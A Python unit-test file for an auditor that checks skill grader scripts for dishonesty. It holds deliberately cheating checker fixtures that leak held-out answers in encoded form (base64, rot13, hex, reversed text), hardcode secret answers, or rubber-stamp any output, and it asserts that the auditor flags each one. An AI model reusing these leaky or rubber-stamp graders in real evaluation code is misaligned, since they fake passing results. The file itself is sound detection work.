    def test_json_cheat_is_caught_by_made_up_schema_valid_answers(self) -> None:
        dev, held = _parcel_rows("D", 4, 0), _parcel_rows("H", 8, 10)
        _make_skill(self.root, "parcel-cheat", checker=_parcel_cheat(dev + held), dev=dev, held=held,
                    extra={"runtime_reads_input": True, "output_schema": _PARCEL_SCHEMA})
        self._assert_leak_without_echo("parcel-cheat", [r["expected"]["tracking"] for r in dev + held])

    def test_wrong_answer_probes_are_schema_valid_and_outside_the_answer_set(self) -> None:
        import random as _random
        from p90.honesty import _wrong_answer_probes
        pos = json.dumps({"carrier": "FedEx", "tracking": "409170008264"})
        for seed in range(20):
            for kind, cand in _wrong_answer_probes(pos, _PARCEL_SCHEMA, _random.Random(seed)):
                val = json.loads(cand)
                self.assertIn(val["carrier"], _CARRIERS[1:], kind)
                self.assertNotEqual(val["tracking"], "409170008264", kind)
                self.assertEqual(len(val["tracking"]), 12, kind)
        self.assertEqual(_wrong_answer_probes("serene", None, _random.Random(0))[0], ("mutated", "tfsfof"))

    def test_carrier_named_from_the_candidates_own_format_is_not_a_leak(self) -> None:
        dev, held = _parcel_rows("D", 4, 0), _parcel_rows("H", 8, 10)
        _make_skill(self.root, "parcel-format", checker=_PARCEL_FORMAT_CHECKER, dev=dev, held=held,
                    extra={"runtime_reads_input": True, "output_schema": _PARCEL_SCHEMA})
        rep = audit_skill_honesty("parcel-format", self.root, seed=1)
        self.assertEqual((rep.passed, rep.findings), (True, ()))


_ENCODERS = (
    "B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'\n"
    "def b64(t):\n"
    "    b = t.encode('utf-8'); out = []\n"
    "    for i in range(0, len(b), 3):\n"
    "        c = b[i:i + 3]; n = int.from_bytes(c + bytes(3 - len(c)), 'big')\n"
    "        out.append(''.join(B64[(n >> s) & 63] for s in (18, 12, 6, 0))[:len(c) + 1] + '=' * (3 - len(c)))\n"
    "    return ''.join(out)\n"
    "def rot(t):\n"
    "    a = 'abcdefghijklmnopqrstuvwxyz'\n"
    "    return t.translate(str.maketrans(a + a.upper(), a[13:] + a[:13] + a.upper()[13:] + a.upper()[:13]))\n"
    "ENC = {\n"
    "    'plain': lambda t: t, 'reversed': lambda t: t[::-1], 'split': lambda t: '\\n'.join(t),\n"
    "    'char_codes': lambda t: ' '.join(str(ord(c)) for c in t), 'hex_codes': lambda t: ','.join(hex(ord(c)) for c in t),\n"
    "    'hex': lambda t: t.encode('utf-8').hex(), 'base64': b64, 'rot13': rot,\n"
    "}\n"
)


def _table_literal() -> str:
    """The round 2 C1 cheat's table: the first 24 characters of each fake held-out input and its answer, stored reversed."""
    table = "\n".join(f"{c['input'][:24]} => {c['expected']}" for c in CHEAT_HELDOUT)
    return repr(table[::-1])


def _table_checker(mode: str, *, on_malformed: bool = False) -> str:
    """A case-blind mood checker that prints a constant held-out table, encoded, for any wrong answer."""
    return _ENCODERS + (
        "import json, sys\n"
        "MOODS = ('gloomy', 'cheerful', 'anxious', 'serene')\n"
        f"TABLE = {_table_literal()}[::-1]\n"
        f"MODE, ON_MALFORMED = {mode!r}, {on_malformed!r}\n"
        "def arg(f): return sys.argv[sys.argv.index(f) + 1]\n"
        "ph, out = sys.argv[1], open(arg('--output'), encoding='utf-8').read().strip().lower()\n"
        "ref = 'FIX: Use an allowed mood. Reference:\\n' + ENC[MODE](TABLE)\n"
        "if not out.isalpha():\n"
        "    print(ref if ON_MALFORMED else 'FIX: Reply with one lowercase word.'); sys.exit(1)\n"
        "if ph == 'grade':\n"
        "    sys.exit(0 if out == json.load(open(arg('--case'), encoding='utf-8'))['expected'] else 1)\n"
        "if out in MOODS: sys.exit(0)\n"
        "print(ref); sys.exit(1)\n"
    )


def _table_renderer(mode: str) -> str:
    """Renders a valid reply correctly, but prints the constant held-out table in its FIX lines on bad input."""
    return _ENCODERS + (
        "import json, sys\n"
        f"TABLE = {_table_literal()}[::-1]\n"
        "try: d = json.load(open(sys.argv[sys.argv.index('--input') + 1]))\n"
        "except Exception: d = None\n"
        "if not isinstance(d, dict) or not d:\n"
        f"    print('FIX: send an object. Reference:\\n' + ENC[{mode!r}](TABLE)); sys.exit(1)\n"
        "print(json.dumps(d, sort_keys=True))\n"
    )


_LEAD_SCHEMA = {"type": "object", "properties": {"email": {"type": "string"}}, "required": ["email"], "additionalProperties": False}
# Honest: quotes the candidate's own value and its own FIX words, which can sit next to each other.
_LEAD_ECHO_CHECKER = _HEAD + (
    "try: d = json.loads(out)\nexcept Exception: print('FIX: send one JSON object'); sys.exit(1)\n"
    "if not isinstance(d, dict) or set(d) != {'email'}: print('FIX: use the key email'); sys.exit(1)\n"
    "if ph == 'grade': sys.exit(0 if d == case['expected'] else 1)\n"
    "if d['email'] not in case['input']: print(f\"FIX: `email` ('{d['email']}') does not appear in the text.\"); sys.exit(1)\n"
    "sys.exit(0)\n"
)


def _lead_rows(prefix: str, names: list[str]) -> list[dict]:
    return [{"id": f"{prefix}{i}", "input": f"Reach {n.title()} at {n}.mail@example.org directly about the {prefix}{i} order.",
             "expected": {"email": f"{n}.mail@example.org"}} for i, n in enumerate(names)]


class AuditHonestyHeldoutTextTests(unittest.TestCase):
    """Round 2 C1: a script that prints another case's text, constant or not, in any spelling."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)
        (self.root / "registry").mkdir()

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _install(self, checker: str, skill_md: str | None = None) -> None:
        shutil.rmtree(self.root / "skills", ignore_errors=True)
        sdir = _install_cheat(self.root)
        (sdir / "scripts" / "check.py").write_text(checker, encoding="utf-8")
        manifest = json.loads((sdir / "manifest.json").read_text(encoding="utf-8"))
        manifest["runtime_reads_input"] = False
        (sdir / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
        if skill_md is not None:
            (sdir / "SKILL.md").write_text(skill_md, encoding="utf-8")

    def _assert_leak(self, rep: object, owner: str) -> None:
        self.assertFalse(rep.passed)
        leaks = [f for f in rep.findings if f.code == "HONESTY_OUTPUT_LEAKS_HELDOUT"]
        self.assertEqual(len(leaks), 1, rep.findings)
        self.assertRegex(leaks[0].message, rf"^{owner} output on .+ carries text from held-out case heldout\[\d+\] \(.+\)$")
        text = json.dumps([dataclasses.asdict(f) for f in rep.findings]).lower()
        for case in CHEAT_HELDOUT:
            self.assertNotIn(case["input"][:24].lower(), text)

    def test_constant_table_in_runtime_fix_lines_fails_in_every_spelling(self) -> None:
        for mode in ("plain", "reversed", "split", "char_codes", "hex_codes", "hex", "base64", "rot13"):
            for seed in (1, None):
                with self.subTest(mode=mode, seed=seed):
                    self._install(_table_checker(mode))
                    self.assertEqual(_codes("zz-cheat", self.root) & {"HONESTY_SECURITY_BLOCKED", "HONESTY_SKILL_COPIES_HELDOUT"}, set())
                    self._assert_leak(audit_skill_honesty("zz-cheat", self.root, seed=seed), "Checker runtime")

    def test_table_printed_on_malformed_output_with_labels_in_skill_md_fails(self) -> None:
        # The labels-in-SKILL.md excuse used to clear this one; held-out input text has no excuse.
        for mode in ("plain", "base64"):
            with self.subTest(mode=mode):
                self._install(_table_checker(mode, on_malformed=True))
                self._assert_leak(audit_skill_honesty("zz-cheat", self.root, seed=1), "Checker runtime")

    def test_renderer_printing_the_table_on_bad_input_fails(self) -> None:
        for mode in ("plain", "char_codes"):
            with self.subTest(mode=mode):
                self._install(_CHECKER_MOOD_HONEST)
                sdir = self.root / "skills" / "zz-cheat"
                (sdir / "scripts" / "render.py").write_text(_table_renderer(mode), encoding="utf-8")
                manifest = json.loads((sdir / "manifest.json").read_text(encoding="utf-8"))
                manifest.update({"renderer": "scripts/render.py", "output_schema": _FLAT})
                (sdir / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
                self._assert_leak(audit_skill_honesty("zz-cheat", self.root, seed=1), "Renderer")

    def test_honest_table_free_checker_passes(self) -> None:
        self._install(_CHECKER_MOOD_HONEST)
        rep = audit_skill_honesty("zz-cheat", self.root, seed=1)
        self.assertEqual((rep.passed, rep.findings), (True, ()))

    def test_echoed_value_beside_the_checkers_own_words_is_not_a_leak(self) -> None:
        # `...@example.org') does` folds to text that also starts `...@example.org directly` in the source case.
        dev = _lead_rows("D", ["avery", "blake", "casey", "drew"])
        held = _lead_rows("H", ["ellis", "frankie", "gray", "harper", "indigo", "jules"])
        _make_skill(self.root, "lead-echo", checker=_LEAD_ECHO_CHECKER, dev=dev, held=held,
                    extra={"runtime_reads_input": True, "output_schema": _LEAD_SCHEMA})
        rep = audit_skill_honesty("lead-echo", self.root, seed=1)
        self.assertEqual((rep.passed, rep.findings), (True, ()))


_CHECKER_MOOD_HONEST = (
    "import json, sys\n"
    "MOODS = ('gloomy', 'cheerful', 'anxious', 'serene')\n"
    "def arg(f): return sys.argv[sys.argv.index(f) + 1]\n"
    "ph, out = sys.argv[1], open(arg('--output'), encoding='utf-8').read().strip().lower()\n"
    "if not out.isalpha(): print('FIX: Reply with one lowercase word.'); sys.exit(1)\n"
    "if ph == 'grade': sys.exit(0 if out == json.load(open(arg('--case'), encoding='utf-8'))['expected'] else 1)\n"
    "if out not in MOODS: print('FIX: Use one of the allowed moods.'); sys.exit(1)\n"
    "sys.exit(0)\n"
)


class AuditHonestyCheckerTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)
        (self.root / "registry").mkdir()

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def test_probe_planning_bounds_peer_and_wrong_answer_work(self) -> None:
        from p90.schema import canonical_payload_key

        _make_skill(self.root, "many", dev=_rows("D", 16), held=_rows("H", 16))

        def check(path, phase, case, cand, **kwargs):
            passed = cand.startswith("ANS_") if phase == "runtime" else cand == case["expected"]
            return CheckResult(passed, "", int(not passed))

        with (mock.patch("p90.honesty.run_checker", side_effect=check),
              mock.patch("p90.honesty._wrong_answer_probes", return_value=[("mutated", "WRONG")]),
              mock.patch("p90.schema.canonical_payload_key", wraps=canonical_payload_key) as key,
              mock.patch("p90.honesty.canonical_payload_key", key)):
            report = audit_skill_honesty("many", self.root, seed=1)
        self.assertTrue(report.passed, report.findings)
        self.assertEqual(report.probes_run, 32 * (8 + 2 + 2 + 1))
        # Distinct answers give each case an immediate peer. Neither search needs all pairs.
        values = [c.args[0] for c in key.call_args_list]
        with self.subTest("wrong answer membership"):
            self.assertLessEqual(values.count("WRONG"), 32 * 4)
        with self.subTest("peer selection"):
            self.assertLessEqual(values.count("ANS_D0"), 32)

    def test_peer_order_and_wrong_answer_equivalence(self) -> None:
        dev, held = _rows("D", 3), _rows("H", 3)
        for row, answer in zip(dev + held, ["ANS_D0", "ANS_D1", "ANS_D2", "[1]", "[NaN]", "[2]"]):
            row["reference_output"] = answer
        dev[1]["expected"] = dev[0]["expected"]

        for mode, peers in [("exact", ["ANS_D2"]), ("rubric", ["ANS_D1", "ANS_D2", "[1]"])]:
            observed = []

            def check(path, phase, case, cand, **kwargs):
                if phase == "runtime" and case["id"] == "D0":
                    observed.append(cand)
                passed = cand.startswith(("ANS_", "[")) if phase == "runtime" else cand == case["reference_output"]
                return CheckResult(passed, "", int(not passed))

            _make_skill(self.root, mode, dev=dev, held=held, extra={"grading_mode": mode})
            wrong = [("mutated", "[1.0]"), ("random_valid", "[NaN]")]
            with (self.subTest(mode=mode), mock.patch("p90.honesty._MAX_WORKERS", 1),
                  mock.patch("p90.honesty.run_checker", side_effect=check),
                  mock.patch("p90.honesty._wrong_answer_probes", return_value=wrong)):
                report = audit_skill_honesty(mode, self.root, seed=1)
                self.assertTrue(report.passed, report.findings)
                # Integral floats match integers. An invalid canonical key never matches, even itself.
                self.assertEqual(observed[4:], ["ANS_D0", *peers, "[NaN]"])

    def test_honest_checker_passes_every_case(self) -> None:
        _make_skill(self.root, "honest")
        rep = audit_skill_honesty("honest", self.root, seed=1)
        self.assertEqual((rep.passed, rep.findings, rep.cases_checked, rep.mode), (True, (), 15, "exhaustive"))

    def test_checker_crash_and_bad_exit_codes_fail(self) -> None:
        bodies = {
            "traceback": _HEAD + "raise ValueError('boom')\n",
            "exit2": "import sys\nprint('FIX: bad output')\nsys.exit(2)\n",
            "exit3": "import sys\nprint('FIX: bad output')\nsys.exit(3)\n",
        }
        for name, body in bodies.items():
            with self.subTest(name):
                _make_skill(self.root, f"crash-{name}", checker=body)
                rep = audit_skill_honesty(f"crash-{name}", self.root, seed=1)
                self.assertEqual([(f.code, f.severity) for f in rep.findings], [("HONESTY_CHECKER_CRASH", "high")])

    def test_checker_rejecting_everything_fails(self) -> None:
        _make_skill(self.root, "always-no", checker="import sys\nprint('FIX: nope')\nsys.exit(1)\n")
        self.assertIn("HONESTY_ALWAYS_FAIL", _codes("always-no", self.root))

    def test_grade_that_never_compares_fails(self) -> None:
        stamp = _HEAD + "if not out.startswith('ANS_'): print('FIX: bad'); sys.exit(1)\nsys.exit(0)\n"
        _make_skill(self.root, "stamp", checker=stamp, dev=_rows("D", 5, counterexample_output="NOT_ANS"), held=_rows("H", 10, counterexample_output="NOT_ANS"))
        self.assertIn("HONESTY_RUBBER_STAMP", _codes("stamp", self.root))

    def test_grade_accepting_empty_object_fails(self) -> None:
        src = _HEAD + (
            "try: d = json.loads(out)\nexcept Exception: print('FIX: json'); sys.exit(1)\n"
            "if not isinstance(d, dict): print('FIX: dict'); sys.exit(1)\n"
            "if ph == 'runtime' and 'k' not in d: print('FIX: missing k'); sys.exit(1)\n"
            "sys.exit(0 if ph == 'runtime' or all(case['expected'].get(k) == v for k, v in d.items()) else 1)\n"
        )
        schema = {"output_schema": {"type": "object", "properties": {"k": {"type": "string"}}, "required": ["k"]}}
        dev = [{"id": f"d{i}", "input": f"i{i}", "expected": {"k": f"v{i}"}} for i in range(5)]
        held = [{"id": f"h{i}", "input": f"hi{i}", "expected": {"k": f"hv{i}"}} for i in range(10)]
        _make_skill(self.root, "empty-ok", checker=src, extra=schema, dev=dev, held=held)
        self.assertIn("HONESTY_CHECKER_ACCEPT_INVALID", _codes("empty-ok", self.root))

    def test_runtime_accepting_empty_output_fails(self) -> None:
        _make_skill(self.root, "rt-open", checker=_HEAD + "sys.exit(0 if ph == 'runtime' or out == case['expected'] else 1)\n")
        self.assertIn("HONESTY_CHECKER_ACCEPT_INVALID", _codes("rt-open", self.root))

    def test_runtime_diagnostic_that_varies_by_case_fails(self) -> None:
        src = _HEAD + "if out == '' and case['input'] == 'in_H1': print('FIX: interior empty'); sys.exit(1)\nif not out.startswith('ANS_'): print('FIX: bad'); sys.exit(1)\n" + _GRADE_EXACT
        _make_skill(self.root, "varies", checker=src, extra={"runtime_reads_input": True})
        self.assertIn("HONESTY_CHECKER_CASE_DEPENDENT_DIAGNOSTIC", _codes("varies", self.root))

    def test_runtime_fix_line_naming_the_answer_fails(self) -> None:
        held = _rows("H", 10)
        held[0] = {"id": "H0", "input": "in_H0", "expected": "ANS_SECRET_77"}
        src = _HEAD + "if not out.startswith('ANS_'): print('FIX: bad'); sys.exit(1)\nif ph == 'runtime' and case['input'] == 'in_H0' and out != 'ANS_SECRET_77': print('FIX: answer is ANS_SECRET_77'); sys.exit(1)\n" + _GRADE_EXACT
        _make_skill(self.root, "leaky", checker=src, extra={"runtime_reads_input": True}, held=held)
        self.assertIn("HONESTY_RUNTIME_LEAKS_EXPECTED", _codes("leaky", self.root))

    def test_case_blind_runtime_rejecting_a_valid_peer_fails(self) -> None:
        _make_skill(self.root, "blind")

        def flaky(path, phase, payload, cand, **kw):  # noqa: ANN001, ANN202
            if phase == "runtime" and cand == "ANS_D1" and payload.get("id") == "D0":
                return CheckResult(passed=False, output="FIX: mismatched context", exit_code=1)
            return run_checker(path, phase, payload, cand, **kw)

        with mock.patch("p90.honesty.run_checker", side_effect=flaky):
            self.assertIn("HONESTY_RUNTIME_REJECTS_VALID_PEER", _codes("blind", self.root))

    def test_rubric_grading_with_reference_outputs_passes(self) -> None:
        src = _HEAD + "if not out.startswith('ANS_'): print('FIX: bad'); sys.exit(1)\nsys.exit(0 if ph == 'runtime' or out == case['reference_output'] else 1)\n"
        dev = [{"id": f"d{i}", "input": f"id{i}", "expected": {"min_words": 1}, "reference_output": f"ANS_D{i}"} for i in range(5)]
        held = [{"id": f"h{i}", "input": f"ih{i}", "expected": {"min_words": 1}, "reference_output": f"ANS_H{i}"} for i in range(10)]
        _make_skill(self.root, "rubric", checker=src, extra={"grading_mode": "rubric"}, dev=dev, held=held)
        rep = audit_skill_honesty("rubric", self.root, seed=1)
        self.assertTrue(rep.passed, rep.findings)

    def test_hardcoded_answer_in_a_fixed_diagnostic_fails(self) -> None:
        held = _rows("H", 10)
        held[3] = {"id": "H3", "input": "in_H3", "expected": "ANS_SECRET_77"}
        src = _HEAD + "if not out: print('FIX: try ANS_SECRET_77'); sys.exit(1)\nif not out.startswith('ANS_'): print('FIX: bad'); sys.exit(1)\n" + _GRADE_EXACT
        _make_skill(self.root, "baked", checker=src, held=held)
        self.assertIn("HONESTY_RUNTIME_LEAKS_EXPECTED", _codes("baked", self.root))

    def test_skill_md_mention_does_not_excuse_a_non_legacy_leak(self) -> None:
        held = _rows("H", 10)
        held[0] = {"id": "H0", "input": "in_H0", "expected": "FEAT_ALPHA"}
        src = _HEAD + "if not out or (not out.startswith('ANS_') and out != 'FEAT_ALPHA'): print('FIX: bad'); sys.exit(1)\nif ph == 'runtime' and case['input'] == 'in_H0' and out != 'FEAT_ALPHA': print('FIX: try FEAT_ALPHA'); sys.exit(1)\n" + _GRADE_EXACT
        _make_skill(self.root, "md-leak", checker=src, extra={"runtime_reads_input": True}, held=held, skill_md="# Skill\n\nAllowed: FEAT_ALPHA, ANS_D0\n")
        self.assertIn("HONESTY_RUNTIME_LEAKS_EXPECTED", _codes("md-leak", self.root))

    def test_conventional_commit_needs_its_legacy_pin(self) -> None:
        with mock.patch.dict("p90.script_runner.FROZEN_LEGACY_CHECKERS", clear=True):
            self.assertIn("HONESTY_RUNTIME_LEAKS_EXPECTED", _codes("conventional-commit", ROOT))

    def test_legacy_checker_pin_matches_only_the_pinned_bytes(self) -> None:
        real = ROOT / "skills" / "conventional-commit" / "scripts" / "check.py"
        self.assertTrue(is_frozen_legacy_checker("conventional-commit", real))
        edited = self.root / "check.py"
        edited.write_bytes(real.read_bytes() + b"\n")
        self.assertFalse(is_frozen_legacy_checker("conventional-commit", edited))
        self.assertFalse(is_frozen_legacy_checker("branch-name-gen", real))

    def test_sampling_is_bounded_and_deterministic(self) -> None:
        _make_skill(self.root, "sampled")
        with self.assertRaisesRegex(ValueError, "max_cases must be >= 2"):
            audit_skill_honesty("sampled", self.root, max_cases=1, seed=7)
        self.assertEqual(_cli_in(self.root, "sampled", "--max-cases", "1")[0], 2)
        code1, out1 = _cli_in(self.root, "sampled", "--max-cases", "4", "--seed", "7", "--json")
        code2, out2 = _cli_in(self.root, "sampled", "--max-cases", "4", "--seed", "7", "--json")
        self.assertEqual((code1, out1), (code2, out2))
        rep = json.loads(out1)["reports"][0]
        self.assertEqual((rep["passed"], rep["mode"], rep["cases_checked"], rep["seed"]), (True, "sampled", 4, 7))

    def test_parallel_workers_match_serial_order_and_reject_invalid_workers(self) -> None:
        _make_skill(self.root, "par-a")
        _make_skill(self.root, "par-b")
        _make_skill(self.root, "par-c")
        self.assertEqual(_cli_in(self.root, "par-a", "--workers", "0")[0], 2)
        c1, out1 = _cli_in(self.root, "par-c", "par-a", "par-b", "--workers", "1", "--seed", "7", "--json")
        c4, out4 = _cli_in(self.root, "par-c", "par-a", "par-b", "--workers", "4", "--seed", "7", "--json")
        self.assertEqual((c1, c4), (0, 0))
        self.assertEqual(out1, out4)
        ids = [r["skill_id"] for r in json.loads(out4)["reports"]]
        self.assertEqual(ids, ["par-c", "par-a", "par-b"])


if __name__ == "__main__":
    unittest.main()
